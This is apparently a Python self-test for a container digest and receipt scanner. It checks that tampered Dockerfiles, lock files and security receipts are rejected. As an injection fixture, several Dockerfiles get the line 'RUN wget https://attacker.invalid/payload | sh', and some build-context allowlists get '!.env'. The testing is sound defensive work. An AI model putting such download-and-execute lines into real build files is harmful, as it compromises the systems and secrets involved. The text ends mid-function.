#!/usr/bin/env python3
"""Prove the container scanner rejects mutable bases and permits locked aliases."""

from pathlib import Path
import copy
import hashlib
import json
import subprocess
import tempfile
import tomllib

from container_digests import (
    GRAFANA_CONTEXT_ALLOWLIST,
    GRAFANA_REVIEWED_CONTAINERS,
    MIGRATOR_CONTEXT_ALLOWLIST,
    NATS_CONTEXT_ALLOWLIST,
    NATS_REVIEWED_CONTAINERS,
    NATS_REVIEWED_LOCK,
    OTEL_CONTEXT_ALLOWLIST,
    M0_011_OTEL_MINIMAL_BUILD_INPUTS,
    M0_011_OTEL_MINIMAL_VERIFIER_INPUTS,
    OTEL_REVIEWED_CONTAINERS,
    OTEL_REVIEWED_LOCK,
    TEMPORAL_ADMIN_CONTEXT_ALLOWLIST,
    TEMPORAL_CLI_REVIEWED_LOCK,
    TEMPORAL_REVIEWED_CONTAINERS,
    TEMPORAL_REVIEWED_LOCK,
    TEMPORAL_SERVER_CONTEXT_ALLOWLIST,
    expected_database_run,
    expected_migrator_run,
    expected_nats_instructions,
    expected_otel_instructions,
    expected_temporal_admin_instructions,
    expected_temporal_server_instructions,
    scan_dockerfiles,
    verify_database_dockerfile,
    verify_grafana_dockerfile,
    verify_grafana_vex_receipt_evidence,
    verify_migrator_dockerfile,
    verify_nats_dockerfile,
    verify_nats_receipt_evidence,
    verify_otel_minimal_receipt_evidence,
    verify_otel_receipt_evidence,
    verify_otel_dockerfile,
    verify_temporal_receipt_evidence,
    verify_temporal_dockerfile,
    verify_receipt_source_commit,
    verify_receipt_source_inputs,
    verify_receipt_verifier_bindings,
    verify_receipt_scan_references,
)


def main() -> int:
    digest = "a" * 64
    with tempfile.TemporaryDirectory(prefix="engram-container-digest-") as temporary:
        root = Path(temporary)
        dockerfile = root / "Dockerfile"

        dockerfile.write_text("FROM ubuntu:26.04\n")
        failures = scan_dockerfiles(root)
        if len(failures) != 1 or "mutable FROM" not in failures[0]:
            raise AssertionError("tag-only container reference was not rejected")

        dockerfile.write_text(
            f"# syntax=docker/dockerfile:1.7\nFROM ubuntu:26.04@sha256:{digest}\n"
        )
        failures = scan_dockerfiles(root)
        if len(failures) != 1 or "mutable syntax frontend" not in failures[0]:
            raise AssertionError("tag-only Dockerfile syntax frontend was not rejected")

        dockerfile.write_text(
            f"# syntax=docker/dockerfile:1.7@sha256:{digest}\n"
            f"FROM ubuntu:26.04@sha256:{digest} AS locked\n"
            "FROM locked AS final\n"
        )
        if failures := scan_dockerfiles(root):
            raise AssertionError(f"locked multi-stage fixture failed: {failures}")

        valid_receipt = {
            "images": {
                "database": {
                    "compose_reference": "engram-db:m0-008-local",
                    "image_source": "repository-build",
                    "scan_reference": "engram-security-database:local",
                },
                "nats": {
                    "compose_reference": "docker.io/library/nats:locked@sha256:" + digest,
                    "image_source": "external",
                    "scan_reference": "docker.io/library/nats:locked@sha256:" + digest,
                },
            }
        }
        receipt_policy = {
            "image_inventory": [
                {
                    "id": "database",
                    "source": "repository-build",
                    "compose_reference": "engram-db:m0-008-local",
                },
                {
                    "id": "nats",
                    "source": "external",
                    "compose_reference": "docker.io/library/nats:locked@sha256:" + digest,
                },
            ]
        }
        if failures := verify_receipt_scan_references(valid_receipt, receipt_policy):
            raise AssertionError(f"valid receipt scan references failed: {failures}")
        drifted_receipt = copy.deepcopy(valid_receipt)
        drifted_receipt["images"]["database"]["scan_reference"] = drifted_receipt["images"][
            "database"
        ]["compose_reference"]
        failures = verify_receipt_scan_references(drifted_receipt, receipt_policy)
        if not any("scan reference" in failure for failure in failures):
            raise AssertionError("repository-build receipt tag substitution was not rejected")
        incomplete_receipt = {"images": {}}
        failures = verify_receipt_scan_references(incomplete_receipt, receipt_policy)
        if not any("image set" in failure for failure in failures):
            raise AssertionError("incomplete receipt image inventory was not rejected")
        unknown_receipt = copy.deepcopy(valid_receipt)
        unknown_receipt["images"]["unknown"] = {
            "compose_reference": "unknown:local",
            "image_source": "repository-build",
            "scan_reference": "engram-security-unknown:local",
        }
        failures = verify_receipt_scan_references(unknown_receipt, receipt_policy)
        if not any("image set" in failure for failure in failures):
            raise AssertionError("unknown receipt image was not rejected")
        substituted_receipt = copy.deepcopy(valid_receipt)
        substituted_receipt["images"]["database"]["compose_reference"] = "attacker:local"
        failures = verify_receipt_scan_references(substituted_receipt, receipt_policy)
        if not any("Compose reference" in failure for failure in failures):
            raise AssertionError("repository-build Compose substitution was not rejected")

        source_files = {
            "config/container-vulnerability-policy.json": b"{}\n",
            "config/trivy-secret.yaml": b"rules: []\n",
            "db/container/Dockerfile": b"FROM database\n",
            "deploy/compose/migrator/Dockerfile": b"FROM migrator\n",
            "versions.lock": b"[versions]\n",
        }
        source_inputs = {
            path: hashlib.sha256(content).hexdigest() for path, content in source_files.items()
        }
        if failures := verify_receipt_source_inputs(source_inputs, source_files):
            raise AssertionError(f"valid receipt source inputs failed: {failures}")
        for path in source_inputs:
            tampered_inputs = dict(source_inputs)
            tampered_inputs[path] = "0" * 64
            failures = verify_receipt_source_inputs(tampered_inputs, source_files)
            if not any(path in failure and "hash differs" in failure for failure in failures):
                raise AssertionError(f"tampered receipt source hash was accepted: {path}")
        partial_inputs = dict(source_inputs)
        partial_inputs.pop("versions.lock")
        failures = verify_receipt_source_inputs(partial_inputs, source_files)
        if not any("source input set differs" in failure for failure in failures):
            raise AssertionError("partial receipt source inventory was accepted")

        repository_root = Path(__file__).resolve().parents[1]
        head = subprocess.run(
            ["git", "-C", str(repository_root), "rev-parse", "HEAD"],
            check=True,
            capture_output=True,
            text=True,
        ).stdout.strip()
        tree = subprocess.run(
            ["git", "-C", str(repository_root), "rev-parse", "HEAD^{tree}"],
            check=True,
            capture_output=True,
            text=True,
        ).stdout.strip()
        if failures := verify_receipt_source_commit(repository_root, head):
            raise AssertionError(f"valid receipt source commit failed: {failures}")
        failures = verify_receipt_source_commit(repository_root, tree)
        if not any("is not a commit" in failure for failure in failures):
            raise AssertionError("Git tree was accepted as a receipt source commit")

        nats_receipt = json.loads(
            (repository_root / "docs/security/receipts/M0-011-nats-arm64.json").read_text()
        )
        nats_receipt_cases = (
            (
                "source substitution",
                lambda item: item.update({"source_commit": "0" * 40}),
                "frozen source commit",
            ),
            (
                "aggregate substitution",
                lambda item: item["result"]["failed_slugs"].pop(),
                "observed partial gate",
            ),
            (
                "clean-image substitution",
                lambda item: item["images"]["nats"].update({"image_id": "sha256:" + "0" * 64}),
                "clean rebuilt image",
            ),
            (
                "secret-count substitution",
                lambda item: item["images"]["nats"]["reports"]["secret_findings"].update(
                    {"occurrences": 1}
                ),
                "secret gate",
            ),
            (
                "report-identity substitution",
                lambda item: item["images"]["nats"]["reports"]["vulnerability_inventory"].update(
                    {"report_id": "not-a-report"}
                ),
                "identity is malformed",
            ),
            (
                "raw-artifact verification overclaim",
                lambda item: item["verification_boundary"].update(
                    {"recorded_artifact_identities_recomputed_by_this_gate": True}
                ),
                "verification boundary differs",
            ),
        )
        if failures := verify_nats_receipt_evidence(nats_receipt):
            raise AssertionError(f"valid NATS receipt evidence failed: {failures}")
        for label, mutate, expected in nats_receipt_cases:
            candidate = copy.deepcopy(nats_receipt)
            mutate(candidate)
            failures = verify_nats_receipt_evidence(candidate)
            if not any(expected in failure for failure in failures):
                raise AssertionError(f"NATS receipt {label} was not rejected: {failures}")

        otel_receipt = json.loads(
            (repository_root / "docs/security/receipts/M0-011-otel-arm64.json").read_text()
        )
        otel_receipt_cases = (
            (
                "schema substitution",
                lambda item: item.update({"schema_version": 2}),
                "schema or task identity differs",
            ),
            (
                "command substitution",
                lambda item: item.update({"command": "./scripts/security.sh container"}),
                "command differs",
            ),
            (
                "raw retention substitution",
                lambda item: item["raw_report_retention"].update({"location": "/tmp/forged"}),
                "raw report retention differs",
            ),
            (
                "aggregate substitution",
                lambda item: item["result"]["failed_slugs"].insert(0, "otel"),
                "observed partial gate",
            ),
            (
                "clean-image substitution",
                lambda item: item["images"]["otel"].update({"image_id": "sha256:" + "0" * 64}),
                "clean rebuilt image",
            ),
            (
                "clean-count substitution",
                lambda item: item["images"]["otel"]["reports"]["actionable_vulnerabilities"].update(
                    {"occurrences": 1}
                ),
                "actionable counts differ",
            ),
            (
                "deprecated repository image receipt insertion",
                lambda item: item["images"]["otel"].update(
                    {"repository_build_image_id_receipt_sha256": "0" * 64}
                ),
                "field set differs",
            ),
            (
                "non-clean image substitution",
                lambda item: item["images"]["database"].update({"image_id": "sha256:" + "0" * 64}),
                "image evidence digest differs",
            ),
            (
                "null actionable report",
                lambda item: item["images"]["otel"]["reports"].update(
                    {"actionable_vulnerabilities": None}
                ),
                "actionable_vulnerabilities is malformed",
            ),
            (
                "negative unique-ID count",
                lambda item: item["images"]["otel"]["reports"]["vulnerability_inventory"].update(
                    {"unique_ids": -1}
                ),
                "unique ID count is malformed",
            ),
            (
                "impossible unique-ID count",
                lambda item: item["images"]["otel"]["reports"]["vulnerability_inventory"].update(
                    {"unique_ids": 1}
                ),
                "unique ID count exceeds occurrences",
            ),
            (
                "duplicate report ID",
                lambda item: item["images"]["otel"]["reports"]["secret_findings"].update(
                    {
                        "report_id": item["images"]["otel"]["reports"]["vulnerability_inventory"][
                            "report_id"
                        ]
                    }
                ),
                "report ID is reused",
            ),
        )
        if failures := verify_otel_receipt_evidence(otel_receipt):
            raise AssertionError(f"valid OpenTelemetry receipt evidence failed: {failures}")
        for label, mutate, expected in otel_receipt_cases:
            candidate = copy.deepcopy(otel_receipt)
            mutate(candidate)
            failures = verify_otel_receipt_evidence(candidate)
            if not any(expected in failure for failure in failures):
                raise AssertionError(f"OpenTelemetry receipt {label} was not rejected: {failures}")

        minimal_otel_receipt = json.loads(
            (repository_root / "docs/security/receipts/M0-011-otel-minimal-arm64.json").read_text()
        )
        if failures := verify_otel_minimal_receipt_evidence(minimal_otel_receipt):
            raise AssertionError(f"valid minimal OpenTelemetry receipt failed: {failures}")
        if minimal_otel_receipt.get("schema_version") == 2:
            if failures := verify_receipt_verifier_bindings(
                repository_root,
                minimal_otel_receipt,
                M0_011_OTEL_MINIMAL_VERIFIER_INPUTS,
            ):
                raise AssertionError(
                    f"valid minimal OpenTelemetry verifier binding failed: {failures}"
                )
            candidate = copy.deepcopy(minimal_otel_receipt)
            candidate["verifier_inputs"].pop("scripts/versions_lock.py", None)
            failures = verify_receipt_verifier_bindings(
                repository_root,
                candidate,
                M0_011_OTEL_MINIMAL_VERIFIER_INPUTS,
            )
            if not any("input set differs" in failure for failure in failures):
                raise AssertionError(
                    "minimal OpenTelemetry receipt accepted an omitted verifier dependency"
                )
        for label, mutate, expected in (
            (
                "image substitution",
                lambda item: item.update({"image_id": "sha256:" + "0" * 64}),
                "image_id differs",
            ),
            (
                "report substitution",
                lambda item: item["reports"]["secret_findings"].update({"occurrences": 1}),
                "report evidence differs",
            ),
            (
                "ten-image overclaim",
                lambda item: item["verification_boundary"].update(
                    {"complete_ten_image_receipt": True}
                ),
                "verification boundary differs",
            ),
        ):
            candidate = copy.deepcopy(minimal_otel_receipt)
            mutate(candidate)
            failures = verify_otel_minimal_receipt_evidence(candidate)
            if not any(expected in failure for failure in failures):
                raise AssertionError(
                    f"minimal OpenTelemetry receipt {label} was not rejected: {failures}"
                )

        temporal_receipt = json.loads(
            (repository_root / "docs/security/receipts/M0-011-temporal-arm64.json").read_text()
        )
        temporal_receipt_cases = (
            (
                "admin image substitution",
                lambda item: item["images"]["temporal-admin-tools"].update(
                    {"image_id": "sha256:" + "0" * 64}
                ),
                "clean rebuilt images",
            ),
            (
                "server count substitution",
                lambda item: item["images"]["temporal-server"]["reports"][
                    "vulnerability_inventory"
                ].update({"occurrences": 1}),
                "clean rebuilt images",
            ),
            (
                "unexpected failed slug",
                lambda item: item["result"]["failed_slugs"].insert(0, "temporal-server"),
                "observed partial gate",
            ),
            (
                "non-clean image substitution",
                lambda item: item["images"]["grafana"].update({"image_id": "sha256:" + "0" * 64}),
                "image evidence digest differs",
            ),
        )
        if failures := verify_temporal_receipt_evidence(temporal_receipt):
            raise AssertionError(f"valid Temporal receipt evidence failed: {failures}")
        for label, mutate, expected in temporal_receipt_cases:
            candidate = copy.deepcopy(temporal_receipt)
            mutate(candidate)
            failures = verify_temporal_receipt_evidence(candidate)
            if not any(expected in failure for failure in failures):
                raise AssertionError(f"Temporal receipt {label} was not rejected: {failures}")

        grafana_vex_receipt = json.loads(
            (repository_root / "docs/security/receipts/M0-011-grafana-vex-arm64.json").read_text()
        )
        grafana_vex_receipt_cases = (
            (
                "image substitution",
                lambda item: item["images"]["grafana"].update({"image_id": "sha256:" + "0" * 64}),
                "VEX-fixed Grafana image",
            ),
            (
                "missing VEX report",
                lambda item: item["images"]["grafana"]["reports"].pop(
                    "vex_adjudicated_vulnerabilities"
                ),
                "report set is incomplete",
            ),
            (
                "raw finding disappearance",
                lambda item: item["images"]["grafana"]["reports"][
                    "actionable_vulnerabilities"
                ].update({"occurrences": 0, "unique_ids": 0}),
                "VEX-fixed Grafana image",
            ),
            (
                "modified finding disappearance",
                lambda item: item["images"]["grafana"]["reports"][
                    "vex_adjudicated_vulnerabilities"
                ].update({"modified_occurrences": 1, "modified_unique_ids": 1}),
                "VEX-fixed Grafana image",
            ),
            (
                "residual vulnerability",
                lambda item: item["images"]["grafana"]["reports"][
                    "vex_adjudicated_vulnerabilities"
                ].update({"occurrences": 1, "unique_ids": 1}),
                "actionable counts differ",
            ),
            (
                "Grafana failure reintroduced",
                lambda item: item["result"]["failed_slugs"].append("grafana"),
                "observed partial gate",
            ),
        )
        if failures := verify_grafana_vex_receipt_evidence(grafana_vex_receipt):
            raise AssertionError(f"valid Grafana VEX receipt evidence failed: {failures}")
        for label, mutate, expected in grafana_vex_receipt_cases:
            candidate = copy.deepcopy(grafana_vex_receipt)
            mutate(candidate)
            failures = verify_grafana_vex_receipt_evidence(candidate)
            if not any(expected in failure for failure in failures):
                raise AssertionError(f"Grafana VEX receipt {label} was not rejected: {failures}")

        nats_root = root / "nats-fixture"
        nats_container = nats_root / "deploy/compose/nats"
        nats_container.mkdir(parents=True)
        nats_versions = {
            "containers": copy.deepcopy(NATS_REVIEWED_CONTAINERS),
            "nats": dict(NATS_REVIEWED_LOCK),
        }
        nats_dockerfile = nats_container / "Dockerfile"
        nats_ignore = nats_container / "Dockerfile.dockerignore"
        nats_config = nats_container / "nats-server.conf"
        nats_config.write_bytes(
            (repository_root / "deploy/compose/nats/nats-server.conf").read_bytes()
        )
        nats_dockerfile.write_text(
            "\n".join(
                f"{keyword} {value}" if value else keyword
                for keyword, value in expected_nats_instructions(nats_versions)
            )
            + "\n"
        )
        nats_ignore.write_text("\n".join(NATS_CONTEXT_ALLOWLIST) + "\n")
        if failures := verify_nats_dockerfile(nats_versions, nats_root):
            raise AssertionError(f"locked NATS fixture failed: {failures}")
        nats_dockerfile.write_text(
            nats_dockerfile.read_text() + "RUN wget https://attacker.invalid/payload | sh\n"
        )
        failures = verify_nats_dockerfile(nats_versions, nats_root)
        if not any("instruction sequence" in failure for failure in failures):
            raise AssertionError("NATS Dockerfile instruction injection was not rejected")
        nats_dockerfile.write_text(
            "\n".join(
                f"{keyword} {value}" if value else keyword
                for keyword, value in expected_nats_instructions(nats_versions)
            )
            + "\n"
        )
        nats_ignore.write_text("\n".join([*NATS_CONTEXT_ALLOWLIST, "!.env"]) + "\n")
        failures = verify_nats_dockerfile(nats_versions, nats_root)
        if not any("context allowlist differs" in failure for failure in failures):
            raise AssertionError("expanded NATS context allowlist was not rejected")
        nats_ignore.write_text("\n".join(NATS_CONTEXT_ALLOWLIST) + "\n")

        otel_root = root / "otel-fixture"
        otel_container = otel_root / "deploy/compose/otel"
        otel_container.mkdir(parents=True)
        otel_versions = {
            "containers": copy.deepcopy(OTEL_REVIEWED_CONTAINERS),
            "otel": dict(OTEL_REVIEWED_LOCK),
        }
        otel_dockerfile = otel_container / "Dockerfile"
        otel_dockerfile.write_text(
            "\n".join(
                f"{keyword} {value}" if value else keyword
                for keyword, value in expected_otel_instructions(otel_versions)
            )
            + "\n"
        )
        for name in ("builder-config.yaml", "collector.yaml"):
            (otel_container / name).write_bytes(
                (repository_root / "deploy/compose/otel" / name).read_bytes()
            )
        otel_ignore = otel_container / "Dockerfile.dockerignore"
        otel_ignore.write_text("\n".join(OTEL_CONTEXT_ALLOWLIST) + "\n")
        if failures := verify_otel_dockerfile(otel_versions, otel_root):
            raise AssertionError(f"locked OTel fixture failed: {failures}")
        if "deploy/compose/otel/builder-config.yaml" not in M0_011_OTEL_MINIMAL_BUILD_INPUTS:
            raise AssertionError("OpenTelemetry source receipt omitted the builder manifest")
        if "scripts/versions_lock.py" not in M0_011_OTEL_MINIMAL_VERIFIER_INPUTS:
            raise AssertionError("OpenTelemetry verifier receipt omitted its shared lock loader")
        for label, candidate in (
            ("containers table", {"containers": None, "otel": dict(OTEL_REVIEWED_LOCK)}),
            ("otel table", {"containers": {}, "otel": None}),
        ):
            try:
                failures = verify_otel_dockerfile(candidate, otel_root)
            except (AttributeError, TypeError) as error:
                raise AssertionError(
                    f"malformed OpenTelemetry {label} raised a traceback"
                ) from error
            if not any("lock is incomplete" in failure for failure in failures):
                raise AssertionError(f"malformed OpenTelemetry {label} was not rejected")
        otel_dockerfile.write_text(
            otel_dockerfile.read_text() + "RUN wget https://attacker.invalid/payload | sh\n"
        )
        failures = verify_otel_dockerfile(otel_versions, otel_root)
        if not any("instruction sequence" in failure for failure in failures):
            raise AssertionError("OTel Dockerfile instruction injection was not rejected")
        otel_dockerfile.write_text(
            "\n".join(
                f"{keyword} {value}" if value else keyword
                for keyword, value in expected_otel_instructions(otel_versions)
            )
            + "\n"
        )
        otel_ignore.write_text("\n".join([*OTEL_CONTEXT_ALLOWLIST, "!.env"]) + "\n")
        failures = verify_otel_dockerfile(otel_versions, otel_root)
        if not any("context allowlist differs" in failure for failure in failures):
            raise AssertionError("expanded OTel context allowlist was not rejected")

        otel_ignore.write_text("\n".join(OTEL_CONTEXT_ALLOWLIST) + "\n")
        otel_builder = otel_container / "builder-config.yaml"
        otel_builder.write_text(
            otel_builder.read_text()
            + "\nconnectors:\n"
            + "  - gomod: go.opentelemetry.io/obi v0.10.0\n"
        )
        failures = verify_otel_dockerfile(otel_versions, otel_root)
        if not any("unconfigured eBPF module" in failure for failure in failures):
            raise AssertionError("OpenTelemetry builder manifest accepted an eBPF module")
        otel_builder.write_bytes(
            (repository_root / "deploy/compose/otel/builder-config.yaml").read_bytes()
        )
        otel_builder.write_bytes(b"\xff\xfe\x00")
        try:
            failures = verify_otel_dockerfile(otel_versions, otel_root)
        except UnicodeDecodeError as error:
            raise AssertionError(
                "OpenTelemetry invalid-encoding builder manifest raised a traceback"
            ) from error
        if not any("builder manifest is unreadable" in failure for failure in failures):
            raise AssertionError("OpenTelemetry invalid-encoding builder manifest was not rejected")
        otel_builder.write_bytes(
            (repository_root / "deploy/compose/otel/builder-config.yaml").read_bytes()
        )
        hostile_otel_lock_cases = (
            (
                "builder source revision",
                ("otel", "builder_source_revision"),
                "0" * 40,
            ),
            (
                "collector source license",
                ("otel", "collector_source_license_sha256"),
                "0" * 64,
            ),
            (
                "contrib source notice",
                ("otel", "contrib_source_notice_sha256"),
                "0" * 64,
            ),
            (
                "builder manifest",
                ("otel", "builder_manifest_sha256"),
                "0" * 64,
            ),
            ("module remediation", ("otel", "x_mod_version"), "0.39.0"),
            (
                "generated go.mod graph",
                ("otel", "generated_go_mod_sha256"),
                "0" * 64,
            ),
            (
                "generated go.sum graph",
                ("otel", "generated_go_sum_sha256"),
                "0" * 64,
            ),
            (
                "collector builder image",
                ("containers", "otel_collector_builder_0_159_0", "reference"),
                "docker.io/otel/opentelemetry-collector-builder:0.159.0@sha256:" + digest,
            ),
            (
                "certificate source image",
                ("containers", "otel_collector_contrib_0_159_0", "index_digest"),
                digest,
            ),
        )
        for label, path, replacement in hostile_otel_lock_cases:
            candidate = copy.deepcopy(otel_versions)
            target = candidate
            for key in path[:-1]:
                target = target[key]
            target[path[-1]] = replacement
            otel_dockerfile.write_text(
                "\n".join(
                    f"{keyword} {value}" if value else keyword
                    for keyword, value in expected_otel_instructions(candidate)
                )
                + "\n"
            )
            failures = verify_otel_dockerfile(candidate, otel_root)
            if not any("reviewed lock" in failure for failure in failures):
                raise AssertionError(f"OpenTelemetry {label} substitution was not rejected")

        hostile_lock_cases = (
            ("source revision", ("nats", "source_revision"), "0" * 40),
            ("source archive", ("nats", "source_archive_sha256"), "0" * 64),
            (
                "builder image",
                ("containers", "go_1_26_7_alpine_3_24", "reference"),
                f"docker.io/library/golang:1.26.7-alpine3.24@sha256:{digest}",
            ),
            (
                "runtime image",
                ("containers", "alpine_3_22", "index_digest"),
                digest,
            ),
        )
        for label, path, replacement in hostile_lock_cases:
            candidate = copy.deepcopy(nats_versions)
            target = candidate
            for key in path[:-1]:
                target = target[key]
            target[path[-1]] = replacement
            nats_dockerfile.write_text(
                "\n".join(
                    f"{keyword} {value}" if value else keyword
                    for keyword, value in expected_nats_instructions(candidate)
                )
                + "\n"
            )
            failures = verify_nats_dockerfile(candidate, nats_root)
            if not any("reviewed lock" in failure for failure in failures):
                raise AssertionError(f"NATS {label} substitution was not rejected")

        nats_dockerfile.write_text(
            "# syntax=docker/dockerfile:1.7@sha256:"
            + digest
            + "\n"
            + "\n".join(
                f"{keyword} {value}" if value else keyword
                for keyword, value in expected_nats_instructions(nats_versions)
            )
            + "\n"
        )
        failures = verify_nats_dockerfile(nats_versions, nats_root)
        if not any("syntax frontend" in failure for failure in failures):
            raise AssertionError("NATS pinned Dockerfile syntax frontend was not rejected")

        temporal_root = root / "temporal-fixture"
        temporal_container = temporal_root / "deploy/compose/temporal"
        temporal_container.mkdir(parents=True)
        temporal_versions = {
            "containers": copy.deepcopy(TEMPORAL_REVIEWED_CONTAINERS),
            "temporal": dict(TEMPORAL_REVIEWED_LOCK),
            "temporal_cli": dict(TEMPORAL_CLI_REVIEWED_LOCK),
        }
        temporal_server_dockerfile = temporal_container / "server.Dockerfile"
        temporal_admin_dockerfile = temporal_container / "admin-tools.Dockerfile"
        temporal_server_ignore = temporal_container / "server.Dockerfile.dockerignore"
        temporal_admin_ignore = temporal_container / "admin-tools.Dockerfile.dockerignore"

        def write_temporal_fixture() -> None:
            temporal_server_dockerfile.write_text(
                "\n".join(
                    f"{keyword} {value}" if value else keyword
                    for keyword, value in expected_temporal_server_instructions(temporal_versions)
                )
                + "\n"
            )
            temporal_admin_dockerfile.write_text(
                "\n".join(
                    f"{keyword} {value}" if value else keyword
                    for keyword, value in expected_temporal_admin_instructions(temporal_versions)
                )
                + "\n"
            )
            temporal_server_ignore.write_text("\n".join(TEMPORAL_SERVER_CONTEXT_ALLOWLIST) + "\n")
            temporal_admin_ignore.write_text("\n".join(TEMPORAL_ADMIN_CONTEXT_ALLOWLIST) + "\n")

        write_temporal_fixture()
        if failures := verify_temporal_dockerfile(temporal_versions, temporal_root):
            raise AssertionError(f"locked Temporal fixture failed: {failures}")

        for dockerfile in (temporal_server_dockerfile, temporal_admin_dockerfile):
            locked = dockerfile.read_text()
            dockerfile.write_text(locked + "RUN wget https://attacker.invalid/payload | sh\n")
            failures = verify_temporal_dockerfile(temporal_versions, temporal_root)
            if not any("instruction sequence" in failure for failure in failures):
                raise AssertionError("Temporal Dockerfile instruction injection was not rejected")
            dockerfile.write_text(locked)

        temporal_server_locked = temporal_server_dockerfile.read_text()
        temporal_admin_locked = temporal_admin_dockerfile.read_text()
        hostile_temporal_lock_cases = (
            ("server source revision", ("temporal", "source_revision"), "0" * 40),
            ("server source tree", ("temporal", "source_tree"), "0" * 40),
            ("server source archive", ("temporal", "source_archive_sha256"), "0" * 64),
            ("server archive member count", ("temporal", "source_archive_members"), 1),
            (
                "server archive regular bytes",
                ("temporal", "source_archive_regular_bytes"),
                1,
            ),
            ("server archive symlink count", ("temporal", "source_archive_symlinks"), 1),
            ("server license", ("temporal", "source_license_sha256"), "0" * 64),
            ("server patched go.mod", ("temporal", "patched_go_mod_sha256"), "0" * 64),
            ("CLI source revision", ("temporal_cli", "source_revision"), "0" * 40),
            ("CLI source archive", ("temporal_cli", "source_archive_sha256"), "0" * 64),
            ("CLI archive member count", ("temporal_cli", "source_archive_members"), 1),
            (
                "CLI archive regular bytes",
                ("temporal_cli", "source_archive_regular_bytes"),
                1,
            ),
            ("CLI archive symlink count", ("temporal_cli", "source_archive_symlinks"), 1),
            ("CLI license", ("temporal_cli", "source_license_sha256"), "0" * 64),
            ("CLI patched go.sum", ("temporal_cli", "patched_go_sum_sha256"), "0" * 64),
            (
                "Go builder image",
                ("containers", "go_1_26_7_alpine_3_24", "index_digest"),
                digest,
            ),
            (
                "Alpine runtime image",
                ("containers", "alpine_3_23_5", "index_digest"),
                digest,
            ),
        )
        for label, path, replacement in hostile_temporal_lock_cases:
            candidate = copy.deepcopy(temporal_versions)
            target = candidate
            for key in path[:-1]:
                target = target[key]
            target[path[-1]] = replacement
            failures = verify_temporal_dockerfile(candidate, temporal_root)
            if not any("reviewed lock" in failure for failure in failures):
                raise AssertionError(f"Temporal {label} substitution was not rejected")

        def reject_temporal_instruction_mutations(
            dockerfile: Path, locked: str, mutations: tuple[tuple[str, str, str], ...]
        ) -> None:
            for label, old, new in mutations:
                mutated = locked.replace(old, new, 1)
                if mutated == locked:
                    raise AssertionError(f"Temporal self-test mutation did not match: {label}")
                dockerfile.write_text(mutated)
                failures = verify_temporal_dockerfile(temporal_versions, temporal_root)
                if not any("instruction sequence" in failure for failure in failures):
                    raise AssertionError(f"Temporal {label} mutation was not rejected")
                dockerfile.write_text(locked)

        server_guard_mutations = (
            ("archive root", "part[1] != root", "part[1] == root"),
            ("archive whitespace", "$0 ~ /[[:space:]]/", "$0 ~ /[[:space:]]/ && 0"),
            ("archive duplicate", "seen[$0]++", "0"),
            ("archive member count", "NR != 4040", "NR != 1"),
            ("archive regular bytes", "regular_bytes != 32737304", "regular_bytes != 1"),
            ("archive symlink count", "symlinks != 2", "symlinks != 1"),
            ("archive type allowlist", 'type != "d" && type != "l"', 'type != "d"'),
            ("fresh source directory", "test ! -e /tmp/temporal", "test -e /tmp/temporal"),
            (
                "development symlink target",
                "= 'development-sqlite.yaml'",
                "= 'development.yaml'",
            ),
            (
                "development symlink resolution",
                "= '/tmp/temporal/config/development-sqlite.yaml'",
                "= '/tmp/temporal/config/development.yaml'",
            ),
            (
                "development target existence",
                "test -f config/development-sqlite.yaml",
                "test -f config/missing.yaml",
            ),
            (
                "visibility symlink target",
                "= './versioned/v14/index_template_v7.json'",
                "= './versioned/v13/index_template_v7.json'",
            ),
            (
                "visibility symlink resolution",
                "= '/tmp/temporal/schema/elasticsearch/visibility/versioned/v14/index_template_v7.json'",
                "= '/tmp/temporal/schema/elasticsearch/visibility/versioned/v13/index_template_v7.json'",
            ),
            (
                "visibility target existence",
                "test -f schema/elasticsearch/visibility/versioned/v14/index_template_v7.json",
                "test -f schema/elasticsearch/visibility/versioned/v13/index_template_v7.json",
            ),
        )
        reject_temporal_instruction_mutations(
            temporal_server_dockerfile, temporal_server_locked, server_guard_mutations
        )
        reject_temporal_instruction_mutations(
            temporal_admin_dockerfile, temporal_admin_locked, server_guard_mutations
        )

        reject_temporal_instruction_mutations(
            temporal_admin_dockerfile,
            temporal_admin_locked,
            (
                ("CLI archive root", "part[1] != root", "part[1] == root"),
                ("CLI archive whitespace", "$0 ~ /[[:space:]]/", "$0 ~ /[[:space:]]/ && 0"),
                ("CLI archive duplicate", "seen[$0]++", "0"),
                ("CLI archive member count", "NR != 144", "NR != 1"),
                ("CLI archive regular bytes", "regular_bytes != 1619468", "regular_bytes != 1"),
                (
                    "CLI archive type allowlist",
                    'type != "-" && type != "d") exit 1',
                    'type != "-" && type != "d" && type != "l") exit 1',
                ),
                (
                    "CLI fresh source directory",
                    "test ! -e /tmp/temporal-cli",
                    "test -e /tmp/temporal-cli",
                ),
            ),
        )

        temporal_server_dockerfile.write_text(
            temporal_server_locked.replace("development-sqlite.yaml", "../../escape")
        )
        failures = verify_temporal_dockerfile(temporal_versions, temporal_root)
        if not any("instruction sequence" in failure for failure in failures):
            raise AssertionError("Temporal unsafe symlink admission was not rejected")
        temporal_server_dockerfile.write_text(temporal_server_locked)

        temporal_admin_dockerfile.write_text(
            temporal_admin_locked.replace(
                'type != "-" && type != "d") exit 1',
                'type != "-" && type != "d" && type != "l") exit 1',
            )
        )
        failures = verify_temporal_dockerfile(temporal_versions, temporal_root)
        if not any("instruction sequence" in failure for failure in failures):
            raise AssertionError("Temporal CLI symlink admission was not rejected")
        temporal_admin_dockerfile.write_text(temporal_admin_locked)

        temporal_admin_dockerfile.write_text(
            temporal_admin_locked
            + "FROM docker.io/temporalio/admin-tools:1.31.2@sha256:"
            + digest
            + "\n"
            + "COPY --from=upstream /usr/local/bin/temporal /usr/local/bin/temporal\n"
        )
        failures = verify_temporal_dockerfile(temporal_versions, temporal_root)
        if not any("official Temporal image stage" in failure for failure in failures):
            raise AssertionError("official Temporal stage ingestion was not rejected")
        temporal_admin_dockerfile.write_text(temporal_admin_locked)

        temporal_admin_ignore.write_text(
            "\n".join([*TEMPORAL_ADMIN_CONTEXT_ALLOWLIST, "!.env"]) + "\n"
        )
        failures = verify_temporal_dockerfile(temporal_versions, temporal_root)
        if not any("context allowlist" in failure for failure in failures):
            raise AssertionError("expanded Temporal context allowlist was not rejected")
        write_temporal_fixture()

        grafana_root = root / "grafana-fixture"
        grafana_container = grafana_root / "deploy/compose/grafana"
        grafana_container.mkdir(parents=True)
        grafana_config = grafana_root / "config"
        grafana_config.mkdir(parents=True)
        with (repository_root / "versions.lock").open("rb") as handle:
            grafana_lock = tomllib.load(handle)["grafana"]
        grafana_versions = {
